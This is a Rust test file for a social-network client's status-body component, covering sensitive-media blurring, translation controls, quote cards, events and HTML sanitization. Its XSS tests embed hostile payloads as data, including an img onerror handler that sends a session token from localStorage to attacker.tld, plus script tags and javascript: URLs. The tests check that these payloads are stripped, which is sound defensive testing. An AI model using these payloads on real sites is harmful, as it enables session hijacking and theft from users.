use leptos::prelude::{Callback, Owner, RenderHtml as _, Set as _, Signal, signal};
use nodus_client_core::model::{
    Account, Attendance, CustomEmoji, MediaAttachment, MediaKind, Mention, Place, Status,
    StatusEvent, Tag, Visibility,
};

use super::translate::{
    self, Translation, TranslationProgress, auto_wanted, can_translate, same_language,
};
use super::{StatusBody, StatusBodyProps};
use crate::media_grid::GalleryMode;

fn sample_status(content: &str, emojis: Vec<CustomEmoji>) -> Status {
    Status {
        id: "1".to_owned(),
        created_at: "2026-01-01T00:00:00Z".to_owned(),
        content: content.to_owned(),
        visibility: Visibility::Public,
        account: Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: String::new(),
            avatar_meta: None,
            created_at: None,
            language: None,
            location: None,
            birthday: None,
            avatar_blurhash: None,
            banner_blurhash: None,
            header: String::new(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
            avatar_decorations: Vec::new(),
            is_cat: false,
            online_status: None,
            followers_visibility: None,
            following_visibility: None,
        },
        favourites_count: 0,
        reblogs_count: 0,
        replies_count: 0,
        favourited: false,
        reblogged: false,
        bookmarked: false,
        reblog: None,
        quote: None,
        in_reply_to_id: None,
        group_id: None,
        emojis,
        url: None,
        sensitive: false,
        spoiler_text: String::new(),
        language: None,
        content_format: None,
        content_source: None,
        media_attachments: Vec::new(),
        mentions: Vec::new(),
        tags: Vec::new(),
        poll: None,
        edited_at: None,
        pinned: None,
        card: None,
        reactions: Vec::new(),
        viewer_reaction: None,
        place: None,
        event: None,
    }
}

fn painted(status: Status, target_language: &str) -> String {
    painted_with_reveal(status, target_language, false)
}

fn painted_with_reveal(status: Status, target_language: &str, revealed_init: bool) -> String {
    painted_with_gallery(status, target_language, revealed_init, GalleryMode::Compact)
}

fn painted_with_gallery(
    status: Status,
    target_language: &str,
    revealed_init: bool,
    gallery: GalleryMode,
) -> String {
    Owner::new().with(|| {
        StatusBody(StatusBodyProps {
            status,
            on_open_media: None,
            on_open_quote: None,
            on_vote: None,
            on_attendance: None,
            interactive: false,
            revealed_init,
            target_language: target_language.to_owned(),
            gallery,
        })
        .to_html()
    })
}

fn attachment(id: &str, sensitive: bool) -> MediaAttachment {
    MediaAttachment {
        id: id.to_owned(),
        kind: MediaKind::Image,
        url: Some(format!("https://files.test/{id}.png")),
        preview_url: Some(format!("https://files.test/{id}-preview.png")),
        remote_url: None,
        description: Some(format!("attachment {id}")),
        blurhash: None,
        meta_width: Some(640),
        meta_height: Some(480),
        sensitive,
        processing_state: None,
        processing_progress: None,
    }
}

#[test]
fn a_sensitive_status_gates_media_until_revealed() {
    let mut status = sample_status("<p>media</p>", Vec::new());
    status.sensitive = true;
    status.media_attachments = vec![attachment("m1", true), attachment("m2", false)];

    let hidden = painted_with_reveal(status.clone(), "en", false);
    assert!(hidden.contains("Sensitive content"), "{hidden}");
    assert!(hidden.contains("Show 2 attachments"), "{hidden}");
    assert_eq!(
        hidden.matches("filter: blur(18px)").count(),
        2,
        "the gate blurs every tile, including an attachment flagged separately: {hidden}"
    );

    let shown = painted_with_reveal(status, "en", true);
    assert!(!shown.contains("Sensitive content"), "{shown}");
    assert!(
        !shown.contains("filter: blur(18px)"),
        "revealing the status unblurs every tile: {shown}"
    );
}

#[test]
fn a_revealed_status_stays_unblurred_across_remounts() {
    let mut status = sample_status("<p>media</p>", Vec::new());
    status.id = "persist-reveal-body-test".to_owned();
    status.sensitive = true;
    status.media_attachments = vec![attachment("m1", true)];

    crate::sensitive::hide(&status.id);
    let initial = painted_with_reveal(status.clone(), "en", false);
    assert!(initial.contains("filter: blur(18px)"), "{initial}");

    crate::sensitive::reveal(&status.id);
    let remounted = painted_with_reveal(status.clone(), "en", false);
    assert!(!remounted.contains("Sensitive content"), "{remounted}");
    assert!(!remounted.contains("filter: blur(18px)"), "{remounted}");

    crate::sensitive::hide(&status.id);
    let hidden_again = painted_with_reveal(status, "en", false);
    assert!(
        hidden_again.contains("filter: blur(18px)"),
        "{hidden_again}"
    );
}

#[test]
fn a_sensitive_attachment_gates_only_itself_on_mixed_status_and_all_when_all_sensitive() {
    let mut mixed = sample_status("<p>media</p>", Vec::new());
    mixed.media_attachments = vec![attachment("m1", true), attachment("m2", false)];

    let hidden = painted_with_reveal(mixed.clone(), "en", false);
    assert!(hidden.contains("Sensitive content"), "{hidden}");
    assert!(hidden.contains("Show attachment"), "{hidden}");
    assert!(
        !hidden.contains("Show 2 attachments"),
        "mixed posts use per-tile overlays: {hidden}"
    );
    assert_eq!(hidden.matches("filter: blur(18px)").count(), 1, "{hidden}");
    assert!(
        hidden.contains("src=\"https://files.test/m2-preview.png\""),
        "safe tile renders immediately: {hidden}"
    );
    assert!(
        !hidden.contains("m1-preview.png"),
        "sensitive tile does not fetch preview before reveal: {hidden}"
    );

    let shown = painted_with_reveal(mixed, "en", true);
    assert!(!shown.contains("Sensitive content"), "{shown}");
    assert!(!shown.contains("filter: blur(18px)"), "{shown}");

    let mut all_sensitive = sample_status("<p>all</p>", Vec::new());
    all_sensitive.media_attachments = vec![attachment("a1", true), attachment("a2", true)];
    let all_hidden = painted_with_reveal(all_sensitive, "en", false);
    assert!(all_hidden.contains("Show 2 attachments"), "{all_hidden}");
    assert_eq!(
        all_hidden.matches("filter: blur(18px)").count(),
        2,
        "{all_hidden}"
    );
}

#[test]
fn more_than_four_attachments_keep_four_tiles_and_report_the_rest() {
    let mut status = sample_status("<p>many</p>", Vec::new());
    status.media_attachments = (0..6)
        .map(|index| attachment(&format!("m{index}"), false))
        .collect();

    let html = painted(status, "en");
    assert_eq!(
        html.matches("<li class=\"relative self-start").count(),
        4,
        "{html}"
    );
    assert!(html.contains("+2"), "{html}");
    assert!(html.contains("2 more attachments"), "{html}");
    assert!(!html.contains("Sensitive content"), "{html}");
}

#[test]
fn status_body_sanitizes_xss_and_prevents_emoji_attribute_breakout() {
    let mut status = sample_status(
        "<p>hi :wave: <a href=\"https://example.com/:wave:\">link</a></p>\
         <img src=x onerror=\"fetch('https://attacker.tld/?'+localStorage.getItem('nodus.session'))\">\
         <script>alert(1)</script>",
        vec![CustomEmoji {
            shortcode: "wave".to_owned(),
            url: "https://cdn.test/wave.png".to_owned(),
            static_url: None,
        }],
    );
    status.url = Some("javascript:alert(1)".to_owned());

    let rendered = painted(status, "en");

    assert!(!rendered.contains("onerror"), "{rendered}");
    assert!(!rendered.contains("attacker.tld"), "{rendered}");
    assert!(!rendered.contains("<script"), "{rendered}");
    assert!(!rendered.contains("javascript:"), "{rendered}");
    assert!(
        rendered.contains("href=\"https://example.com/:wave:\""),
        "{rendered}"
    );
    assert_eq!(
        rendered
            .matches("src=\"https://cdn.test/wave.png\"")
            .count(),
        1,
        "{rendered}"
    );
}

#[test]
fn mention_and_tag_metadata_are_not_repeated_as_chips_below_the_body() {
    let mut status = sample_status("<p>@alice filed under #rust</p>", Vec::new());
    status.mentions = vec![Mention {
        id: "1".to_owned(),
        username: "alice".to_owned(),
        acct: "alice@example.org".to_owned(),
        url: "https://example.org/@alice".to_owned(),
    }];
    status.tags = vec![Tag {
        id: Some("2".to_owned()),
        name: "rust".to_owned(),
        url: "https://example.org/tags/rust".to_owned(),
        history: Vec::new(),
        following: false,
        statuses_count: None,
        following_count: None,
    }];

    let rendered = painted(status, "en");

    assert!(rendered.contains("@alice filed under #rust"), "{rendered}");
    assert!(!rendered.contains("Open this profile"), "{rendered}");
    assert!(!rendered.contains("Open this hashtag"), "{rendered}");
    assert!(!rendered.contains("badge"), "{rendered}");
}

#[test]
fn the_permalink_is_kept_right_aligned_and_dropped_when_unsafe() {
    let mut status = sample_status("<p>public</p>", Vec::new());
    status.url = Some("https://example.org/@alice/1".to_owned());
    let rendered = painted(status, "en");
    assert!(rendered.contains("justify-end"), "{rendered}");
    assert!(
        rendered.contains("href=\"https://example.org/@alice/1\""),
        "{rendered}"
    );
    assert!(rendered.contains("Original"), "{rendered}");

    let mut unsafe_status = sample_status("<p>public</p>", Vec::new());
    unsafe_status.url = Some("javascript:alert(1)".to_owned());
    let rendered = painted(unsafe_status, "en");
    assert!(!rendered.contains("Original"), "{rendered}");
    assert!(!rendered.contains("javascript:"), "{rendered}");

    let rendered = painted(sample_status("<p>no permalink</p>", Vec::new()), "en");
    assert!(!rendered.contains("Original"), "{rendered}");
}

#[test]
fn status_body_blocks_unclosed_tag_and_open_quote_xss_on_ssr() {
    for payload in [
        "<img src=x onerror=\"alert(1)\" ",
        "<img src=x onerror=\"alert(1)\" alt=\"",
    ] {
        let status = sample_status(payload, Vec::new());
        let rendered = painted(status, "en");

        assert!(!rendered.contains("<img"), "{rendered}");
        assert!(!rendered.contains("onerror"), "{rendered}");
        assert!(!rendered.contains("alert(1)"), "{rendered}");
    }
}

#[test]
fn a_status_without_a_quote_draws_no_quote_card() {
    let rendered = painted(sample_status("<p>plain</p>", Vec::new()), "en");
    assert!(!rendered.contains("data-quote"), "{rendered}");
}

#[test]
fn a_quoted_status_draws_one_sanitized_card_and_never_a_nested_quote() {
    let wave = CustomEmoji {
        shortcode: "wave".to_owned(),
        url: "https://cdn.test/wave.png".to_owned(),
        static_url: None,
    };
    let mut nested = sample_status("<p>deeply nested secret</p>", Vec::new());
    nested.id = "118".to_owned();
    let mut quoted = sample_status(
        "<p>quoted :wave:</p><img src=x onerror=\"alert(1)\"><script>steal()</script>",
        vec![wave.clone()],
    );
    quoted.id = "119".to_owned();
    quoted.account.acct = "bob@remote.example".to_owned();
    quoted.account.display_name = ":wave: Bob".to_owned();
    quoted.account.emojis = vec![wave];
    quoted.url = Some("https://remote.example/@bob/119".to_owned());
    quoted.quote = Some(Box::new(nested));
    let mut status = sample_status("<p>main</p>", Vec::new());
    status.quote = Some(Box::new(quoted));

    let rendered = painted(status, "en");

    assert_eq!(
        rendered.matches("<aside data-quote").count(),
        1,
        "only one quote level is drawn: {rendered}"
    );
    assert!(
        rendered.contains("href=\"/@bob@remote.example/119\""),
        "{rendered}"
    );
    assert!(rendered.contains("quoted"), "{rendered}");
    assert!(rendered.contains("Bob"), "{rendered}");
    assert!(!rendered.contains("deeply nested secret"), "{rendered}");
    assert!(!rendered.contains("onerror"), "{rendered}");
    assert!(!rendered.contains("steal()"), "{rendered}");
    assert_eq!(
        rendered
            .matches("src=\"https://cdn.test/wave.png\"")
            .count(),
        2,
        "the quote's emoji expand in its name and body: {rendered}"
    );
}

#[test]
fn two_codes_of_the_same_language_match_by_primary_subtag() {
    assert!(same_language("en-US", "en"));
    assert!(same_language("pt_BR", "pt"));
    assert!(!same_language("en", "de"));
}

#[test]
fn a_post_translates_only_when_it_has_text_and_names_another_language() {
    assert!(can_translate(Some("fr"), "en", true));
    assert!(!can_translate(Some("en-US"), "en", true));
    assert!(can_translate(None, "en", true));
    assert!(can_translate(Some("  "), "en", true));
    assert!(!can_translate(Some("fr"), "en", false));
}

#[test]
fn the_automatic_path_asks_once_and_never_over_an_original_choice() {
    let idle = TranslationProgress::Idle;
    assert!(auto_wanted(true, false, idle, false));
    for (offered, dismissed, progress, attempted) in [
        (false, false, idle, false),
        (true, true, idle, false),
        (true, false, TranslationProgress::InFlight, false),
        (true, false, TranslationProgress::Shown, false),
        (true, false, idle, true),
    ] {
        assert!(
            !auto_wanted(offered, dismissed, progress, attempted),
            "{offered} {dismissed} {progress:?} {attempted}"
        );
    }
}

#[test]
fn ssr_paints_the_manual_translate_control_and_never_auto_translates() {
    let mut status = sample_status("<p>bonjour</p>", Vec::new());
    status.language = Some("fr".to_owned());

    let rendered = painted(status, "en");
    assert!(rendered.contains("Translate"), "{rendered}");
    assert!(!rendered.contains("Translating…"), "{rendered}");
    assert!(!rendered.contains("Show original"), "{rendered}");
}

#[test]
fn the_translate_control_announces_progress_and_errors() {
    let rendered = Owner::new().with(|| {
        let (translating, set_translating) = signal(false);
        let (translated, _) = signal(None::<Translation>);
        let (error, set_error) = signal(None::<String>);
        set_translating.set(true);
        set_error.set(Some("The translation service is away.".to_owned()));
        translate::control(
            Signal::derive(|| true),
            translating,
            translated,
            error,
            Callback::new(|()| {}),
        )
        .to_html()
    });
    // The state word is the live region: `Translating…` replaces the label inside a node
    // that was already on the page, so a screen reader announces it (HIG C4).
    assert!(rendered.contains("Translating…"), "{rendered}");
    assert!(rendered.contains("role=\"status\""), "{rendered}");
    assert!(rendered.contains("role=\"alert\""), "{rendered}");
    assert!(
        rendered.contains("The translation service is away."),
        "{rendered}"
    );
}

#[test]
fn a_skipped_translation_response_does_not_claim_translated_state() {
    let skipped: translate::TranslateResponse = serde_json::from_str(
        r#"{"content":"<p>こんにちは</p>","spoiler":null,"detected_language":"ja","provider":"libretranslate","translated":false}"#,
    )
    .unwrap();
    assert!(translate::translation_from_response(skipped).is_none());

    let translated: translate::TranslateResponse = serde_json::from_str(
        r#"{"content":"<p>Hello</p>","spoiler":null,"detected_language":"ja","provider":"libretranslate","translated":true}"#,
    )
    .unwrap();
    let value = translate::translation_from_response(translated).expect("translated state");
    assert_eq!(value.content, "<p>Hello</p>");
}

#[test]
fn client_cache_key_includes_source_and_format() {
    let ja = translate::client_cache_key(Some("ja"), "en", "<p>こんにちは</p>", None);
    let fr = translate::client_cache_key(Some("fr"), "en", "<p>こんにちは</p>", None);
    assert_ne!(ja, fr);
    assert!(ja.contains("ja"), "{ja}");
    assert!(ja.contains("html"), "{ja}");
    let text = translate::client_cache_key(Some("ja"), "en", "こんにちは", None);
    assert!(text.contains("text"), "{text}");
}

#[test]
fn a_skipped_translation_is_cached_separately_and_keeps_the_original() {
    translate::store_cached_translation(
        Some("ja"),
        "en",
        "<p>キャッシュskip</p>",
        None,
        translate::CachedTranslation::Skipped,
    );
    assert_eq!(
        translate::cached_translation(Some("ja"), "en", "<p>キャッシュskip</p>", None),
        Some(translate::CachedTranslation::Skipped)
    );
    assert_eq!(
        translate::cached_translation(Some("ko"), "en", "<p>キャッシュskip</p>", None),
        None
    );
    let translated = Translation {
        content: "<p>Hello</p>".to_owned(),
        spoiler: None,
    };
    translate::store_cached_translation(
        Some("ja"),
        "en",
        "<p>こんにちは</p>",
        None,
        translate::CachedTranslation::Translated(translated.clone()),
    );
    assert_eq!(
        translate::cached_translation(Some("ja"), "en", "<p>こんにちは</p>", None),
        Some(translate::CachedTranslation::Translated(translated))
    );
    let rendered = Owner::new().with(|| {
        let (translating, _) = signal(false);
        let (translated, _) = signal(None::<Translation>);
        let (error, _) = signal(None::<String>);
        translate::control(
            Signal::derive(|| true),
            translating,
            translated,
            error,
            Callback::new(|()| {}),
        )
        .to_html()
    });
    assert!(rendered.contains("Translate"), "{rendered}");
    assert!(!rendered.contains("Show original"), "{rendered}");
    assert!(!rendered.contains("Translating…"), "{rendered}");
}

#[test]
fn same_language_recognizes_script_and_region_subtags() {
    assert!(same_language("zh-Hans", "zh"));
    assert!(same_language("zh-CN", "zh"));
    assert!(same_language("ja-JP", "ja"));
    assert!(!same_language("zh-Hans", "ja"));
}

#[test]
fn the_prop_target_language_is_the_fallback_without_a_browser_preference() {
    let mut status = sample_status("<p>bonjour</p>", Vec::new());
    status.language = Some("en".to_owned());

    let rendered = painted(status, "de");
    assert!(rendered.contains("Translate"), "{rendered}");
}

#[test]
fn an_opened_status_body_shows_the_whole_gallery_and_keeps_the_sensitive_gate() {
    let mut status = sample_status("<p>many</p>", Vec::new());
    status.sensitive = true;
    status.media_attachments = (0..6)
        .map(|index| attachment(&format!("m{index}"), index == 0))
        .collect();

    let hidden = painted_with_gallery(status.clone(), "en", false, GalleryMode::Full);
    assert_eq!(
        hidden.matches("<li class=\"relative self-start").count(),
        6,
        "{hidden}"
    );
    assert!(hidden.contains("Sensitive content"), "{hidden}");
    assert!(hidden.contains("Show 6 attachments"), "{hidden}");
    assert!(!hidden.contains("more attachments"), "{hidden}");
    assert!(!hidden.contains("+2"), "{hidden}");
    assert!(
        !hidden.contains("loading=\"eager\""),
        "a veiled gallery must not fetch its images before reveal: {hidden}"
    );

    let shown = painted_with_gallery(status, "en", true, GalleryMode::Full);
    assert_eq!(
        shown.matches("<li class=\"relative self-start").count(),
        6,
        "{shown}"
    );
    assert!(!shown.contains("Sensitive content"), "{shown}");
    assert!(!shown.contains("+2"), "{shown}");
    assert_eq!(
        shown.matches("loading=\"eager\"").count(),
        6,
        "an opened full gallery preloads all six images: {shown}"
    );
    assert!(!shown.contains("loading=\"lazy\""), "{shown}");
}

#[test]
fn a_status_body_draws_its_preview_card_once() {
    let mut status = sample_status("<p>link https://example.test/article</p>", Vec::new());
    status.card = Some(nodus_client_core::model::PreviewCard {
        url: "https://example.test/article".to_owned(),
        title: "A page".to_owned(),
        description: "Page description".to_owned(),
        card_type: "link".to_owned(),
        kind: nodus_client_core::model::PreviewCardKind::Link,
        ..nodus_client_core::model::PreviewCard::default()
    });

    let rendered = painted(status, "en");

    assert_eq!(
        rendered.matches("data-preview-card").count(),
        1,
        "{rendered}"
    );
    assert!(rendered.contains("A page"), "{rendered}");
    assert!(
        rendered.contains("href=\"https://example.test/article\""),
        "{rendered}"
    );
    assert!(rendered.contains("target=\"_blank\""), "{rendered}");
}

#[test]
fn a_status_body_draws_place_name_coordinates_and_map_link() {
    let mut status = sample_status("<p>at the venue</p>", Vec::new());
    status.place = Some(Place {
        name: "Rust Camp".to_owned(),
        latitude: Some(59.9123),
        longitude: Some(10.7522),
        url: Some("https://example.test/rust-camp".to_owned()),
    });

    let rendered = painted(status, "en");
    assert!(rendered.contains("Rust Camp"), "{rendered}");
    assert!(rendered.contains("59.9123, 10.7522"), "{rendered}");
    assert!(
        rendered.contains("href=\"https://example.test/rust-camp\""),
        "{rendered}"
    );
}

#[test]
fn a_place_without_a_url_links_to_a_map_search_from_its_coordinates() {
    let mut status = sample_status("<p>at the venue</p>", Vec::new());
    status.place = Some(Place {
        name: "Rust Camp".to_owned(),
        latitude: Some(59.9123),
        longitude: Some(10.7522),
        url: None,
    });

    let rendered = painted(status, "en");
    assert!(
        rendered.contains("https://www.openstreetmap.org/?mlat=59.9123&amp;mlon=10.7522"),
        "{rendered}"
    );
}

#[test]
fn a_status_body_draws_event_times_counts_and_viewer_attendance() {
    let mut status = sample_status("<p>party</p>", Vec::new());
    status.event = Some(StatusEvent {
        start_time: "2026-12-01T18:00:00Z".to_owned(),
        end_time: Some("2026-12-01T21:00:00Z".to_owned()),
        will_attend: 42,
        might_attend: 17,
        will_not_attend: 9,
        viewer_attendance: Some(Attendance::MightAttend),
    });

    let rendered = painted(status, "en");
    assert!(rendered.contains("2026-12-01T18:00:00Z"), "{rendered}");
    assert!(rendered.contains("2026-12-01 18:00 UTC"), "{rendered}");
    assert!(rendered.contains("2026-12-01T21:00:00Z"), "{rendered}");
    assert!(rendered.contains("2026-12-01 21:00 UTC"), "{rendered}");
    assert!(rendered.contains("Will attend"), "{rendered}");
    assert!(rendered.contains("Might attend"), "{rendered}");
    assert!(rendered.contains("Can’t attend"), "{rendered}");
    assert!(rendered.contains(">42<"), "{rendered}");
    assert!(rendered.contains(">17<"), "{rendered}");
    assert!(rendered.contains(">9<"), "{rendered}");
    assert_eq!(
        rendered.matches("aria-pressed=\"true\"").count(),
        1,
        "{rendered}"
    );
    assert_eq!(
        rendered.matches("aria-pressed=\"false\"").count(),
        2,
        "{rendered}"
    );
    assert!(rendered.contains("btn-primary"), "{rendered}");
    assert!(rendered.contains("disabled"), "{rendered}");
}

#[test]
fn a_content_warning_expands_custom_emoji_shortcodes() {
    let mut status = sample_status("<p>hidden</p>", vec![]);
    status.spoiler_text = ":blobcat_frustration:".to_owned();
    status.emojis = vec![CustomEmoji {
        shortcode: "blobcat_frustration@misskey.io".to_owned(),
        url: "https://cdn.test/blobcat.png".to_owned(),
        static_url: None,
    }];
    let rendered = painted(status, "en");
    assert!(
        rendered.contains("src=\"https://cdn.test/blobcat.png\""),
        "{rendered}"
    );
    assert!(!rendered.contains(">:blobcat_frustration:<"), "{rendered}");
}

#[test]
fn a_plain_status_body_omits_place_and_event_blocks() {
    let rendered = painted(sample_status("<p>plain</p>", Vec::new()), "en");
    assert!(!rendered.contains("Will attend"), "{rendered}");
    assert!(!rendered.contains("openstreetmap.org"), "{rendered}");
}

#[test]
fn a_content_warning_hides_place_and_event_blocks_until_opened() {
    let mut status = sample_status("<p>details</p>", Vec::new());
    status.spoiler_text = "Event details".to_owned();
    status.place = Some(Place {
        name: "Secret Venue".to_owned(),
        latitude: Some(59.9123),
        longitude: Some(10.7522),
        url: None,
    });
    status.event = Some(StatusEvent {
        start_time: "2026-12-01T18:00:00Z".to_owned(),
        end_time: None,
        will_attend: 3,
        might_attend: 1,
        will_not_attend: 0,
        viewer_attendance: None,
    });

    let hidden = painted_with_reveal(status.clone(), "en", false);
    assert!(!hidden.contains("Secret Venue"), "{hidden}");
    assert!(!hidden.contains("Will attend"), "{hidden}");

    let shown = painted_with_reveal(status, "en", true);
    assert!(shown.contains("Secret Venue"), "{shown}");
    assert!(shown.contains("Will attend"), "{shown}");
}

#[test]
fn event_time_formats_rfc3339_cleanly_with_raw_fallback() {
    use super::place_event::format_event_time;
    assert_eq!(
        format_event_time("2026-12-01T18:00:00Z"),
        "2026-12-01 18:00 UTC"
    );
    assert_eq!(
        format_event_time("2026-12-01T18:00:00.500+02:00"),
        "2026-12-01 18:00 (+02:00)"
    );
    assert_eq!(format_event_time("later today"), "later today");
}
